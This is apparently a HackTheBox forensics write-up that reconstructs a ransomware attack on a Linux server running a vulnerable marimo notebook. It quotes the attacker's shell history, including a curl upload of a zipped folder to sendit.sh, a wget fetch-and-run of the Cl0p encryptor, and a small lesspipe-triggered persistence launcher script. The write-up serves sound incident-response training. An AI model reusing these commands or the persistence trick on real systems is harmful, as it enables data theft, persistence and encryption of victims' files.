---
title: Oldie
date: 2026-12-04
summary: A Linux server running a vulnerable marimo notebook ends up encrypted. The attacker gets root through a gdb capability, hides persistence in lesspipe, ships data out with curl and runs a Cl0p ELF encryptor.
platform: HackTheBox
category: Incident Response / Linux Forensics
image: /uploads/oldie-logo.png
featured: false
skills:
  - "Linux and container forensics: Linux incident response triage (UAC)"
  - "Linux and container forensics: Linux filesystem timeline analysis"
  - "Malware analysis: Ransomware investigation"
  - "Incident response: Persistence analysis"
  - "Incident response: Privilege escalation analysis"
  - "Incident response: Data exfiltration investigation"
  - "Investigation and reporting: Initial access and root cause analysis"
  - "Investigation and reporting: Incident timeline reconstruction"
  - "Investigation and reporting: MITRE ATT&CK mapping"
tools:
  - UAC triage
  - mactime
  - Timeline Explorer
  - Hybrid Analysis
  - SentinelOne Cl0p ELF decryptor
mitre:
  - T1190
  - T1059.004
  - T1548.001
  - T1554
  - T1036.005
  - T1571
  - T1105
  - T1560.001
  - T1567
  - T1070.004
  - T1486
tags:
  - Digital forensics
  - Sherlock
draft: false
---

**Victim:** Linux server, user `irek` (`192.168.112.150`)

## Scenario

> Applications remain one of the most significant risks to enterprise environments. In a recent incident, a ransomware attack was detected on our client's Linux server, triggering an immediate alert. The affected system was quickly isolated, and a triage process was initiated to begin analysis and support rapid business recovery.

The evidence is a UAC triage collection taken on 18 April 2026: a copy of the file system, live response output and a bodyfile. I built a timeline from the bodyfile with `mactime` and worked through it in Timeline Explorer. All times below are **UTC** (the server itself was set to UTC+2).

***

## Tasks

### Task 1: The exploited CVE

> What is the CVE ID related to the remote code execution flaw in an application on the server that led to the initial compromise through this app?

`irek`'s home directory holds encrypted files with `.C_I_0P` companions, a ransom note, `marimo.log` and a file oddly named `=0.23.0`.

![irek's home directory](/uploads/oldie-01.png)

`=0.23.0` is not a version marker by itself. It contains `pip` output: running `pip install marimo>=0.23.0` without quotes makes the shell treat `>` as a redirect into a file called `=0.23.0`.

**CVE-2026-39987** affects marimo before 0.23.0: the terminal WebSocket endpoint `/terminal/ws` allows remote code execution without authentication ([NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-39987)).

The version evidence is mixed. The installed package metadata is `marimo-0.20.4` (vulnerable), while the server state file reports `0.23.1`, the version `pip` installed a few minutes before 0.20.4 appeared. I could not reconcile the two, and I found no request log showing the exploit itself, so this entry point is an inference.

**Answer:** `CVE-2026-39987`

### Task 2: Onion link

> What is the Onion link provided by the ransomware operators for a line of communication?

The note, `README_C_I_0P.TXT`, gives two email addresses and a Tor chat link:

![Ransom note](/uploads/oldie-02.png)

**Answer:** `http://6v4q5w7di74grj2vtmikzgx2tnq5eagyg2cubpcnqrvvee2ijpmprzqd.onion/remote0/93868e77-1331-411a-9643-dc9ad26a5095?secret=lasalle`

### Task 3: Last execution of the app

> To narrow down the attack timeline, what is the last execution time in UTC of the vulnerable application on the server?

An application that runs usually leaves a fresh log or state file behind. Filtering the timeline for `marimo` shows `~/marimo.log` and `~/.local/state/marimo/servers/0.0.0.0_2718.json` created together. The JSON records `started_at` **2026-04-15 14:16:18**, the last execution of the app.

![marimo entries in the timeline](/uploads/oldie-03.png)

**Answer:** `2026-04-15 14:16:18`

### Task 4: Privilege escalation vector

> Which binary file was identified as a privilege escalation vector that allowed the attacker to gain root access?

SUID checks are not enough here. UAC's `system/getcap.txt` shows that `gdb` holds `cap_setuid` and `cap_setgid`:

![getcap output](/uploads/oldie-04.png)

**Answer:** `/usr/bin/gdb`

### Task 5: Time of root access

> When did the attacker achieve vertical privilege escalation?

A debugger with `cap_setuid` can switch to UID 0 from its embedded Python, a [well-known GTFOBins technique](https://gtfobins.github.io/gtfobins/gdb/). The binary's last access is **16:30:36**:

![gdb access time](/uploads/oldie-05.png)

The files the attacker wrote afterwards (`semanage.sh`, `semanage`, `lesspipe`, `gameover`) are owned by **UID 0 but GID 1000**. That fits a shell that changed its user ID to root while keeping `irek`'s group. The history also shows `rm linpeas.sh`, an enumeration script that flags this kind of misconfiguration.

Access time only keeps the latest recorded read, so treat it as weaker evidence than a log entry.

**Answer:** `2026-04-15 16:30:36`

### Task 6: Persistence trigger

> After gaining root access on the system, the attacker established stealth persistence by tampering with a system script. What is the full path of the binary involved in triggering this persistence mechanism?

Filtering `/usr/bin` for modified files during the attack window surfaces two entries that stand out: `semanage` and `lesspipe`.

![Modified files in /usr/bin](/uploads/oldie-06.png)

`lesspipe` is the preprocessor `less` calls to display archives. One line was added to its `.tar.gz` branch:

![Injected line in lesspipe](/uploads/oldie-07.png)

**Answer:** `/usr/bin/lesspipe`

### Task 7: Executed file

> What file was configured to be executed whenever the persistence mechanism would trigger?

With that line in place, viewing a `.tar.gz` with `less` also runs `/etc/selinux/semanage.sh`, which starts the binary in the background:

![semanage.sh](/uploads/oldie-08.png)

```bash
#!/bin/bash
chmod +x /usr/bin/semanage 2>/dev/null
nohup /usr/bin/semanage  >/dev/null 2>&1 &
exit 0
```

**Answer:** `/etc/selinux/semanage.sh`

### Task 8: C2 address

> What is the C2 IP address and port used by the attacker to receive connections from the compromised system?

The names imitate real SELinux tooling. Hybrid Analysis scores the 30 MB `semanage` binary 100/100 malicious and shows it connecting to **`172.168.40.23:1337`** over TCP:

![Hybrid Analysis network activity](/uploads/oldie-09.png)

SHA-256 of `semanage`: `afc301d270c0c01567cc2205b0974daefc643bcc7a233c21d5350b912120becd`

**Answer:** `172.168.40.23:1337`

### Task 9: Exfiltration command

> What is the full command used to exfiltrate data from the system?

`irek`'s `.bash_history` records the whole sequence:

![bash history](/uploads/oldie-10.png)

```bash
zip -r gegheiogow.zip htb_stuff_sensitve
curl sendit.sh -T gegheiogow.zip
rm gegheiogow.zip
```

**Answer:** `curl sendit.sh -T gegheiogow.zip`

### Task 10: Start of exfiltration

> At what exact time did the exfiltration of internal data to an external location begin?

`curl` was installed at 17:03:56 and last accessed at **17:05:18**, which is when the upload began. The archive held the `Important_Stuff/htb_stuff_sensitve` folder: certifications, company overview, subscription plans and user profiles.

**Answer:** `2026-04-15 17:05:18`

### Task 11: The encryptor

> Following the data exfiltration phase, the attacker initiated the final stage of the attack. What is the full path of the ransomware encryptor?

From the same history, the attacker moved into a folder meant for sound files and fetched the payload:

```bash
cd .local/share/sounds
wget http://sendit.sh/Hi4a7/gameover
chmod +x gameover
./gameover
```

The encryptor's path is **`/home/irek/.local/share/sounds/gameover`**, a statically linked 32-bit ELF. Ransom notes appear across the file system from 17:06:39.

SHA-256 of `gameover`: `1c3de9c1624969f1d6d12837147a84aeacdc869e7b674cc885c51ab028371f9f`

**Answer:** `/home/irek/.local/share/sounds/gameover`

### Task 12: Fifth user profile

> The exfiltrated data includes user profile–related sensitive information. What is the points value associated with the fifth user profile?

The `.C_I_0P` extension matches the Linux variant of Cl0p, whose encryption is flawed. SentinelOne published a [decryptor](https://github.com/SentineLabs/Cl0p-ELF-Decryptor) that reads each `.C_I_0P` key file and writes a `.decrypted_by_S1` copy next to the encrypted file.

One catch: `.bash_history` was written again after encryption, so the original was already readable and the "decrypted" copy came out garbled at the start. Check both versions before replacing anything.

The recovered user profiles show what left the server. The fifth profile, for example, has **6,689** points:

![Recovered user profile](/uploads/oldie-11.png)

**Answer:** `6689`

***

## Lessons learned

**Where I got stuck**

- **Privilege escalation vector.** I could not find it until I checked `getcap.txt`.
- **The tampered system script.** Filtering `/usr/bin` for modified (`m`) entries inside the attack window exposed it.
- **Last execution of the app.** Running an application usually creates a log or state file, so those timestamps answer the question.

**What to take away**

- Audit file capabilities along with SUID bits. `gdb` should never hold `cap_setuid`.
- Ordinary helpers such as `lesspipe` can carry persistence. Verify package files after an incident.
- Patch marimo to 0.23.0 or later, and do not expose notebook servers on `0.0.0.0`.

***

## References

- [NVD: CVE-2026-39987](https://nvd.nist.gov/vuln/detail/CVE-2026-39987)
- [GTFOBins: gdb](https://gtfobins.github.io/gtfobins/gdb/)
- [SentinelLabs: Cl0p ELF decryptor](https://github.com/SentineLabs/Cl0p-ELF-Decryptor)
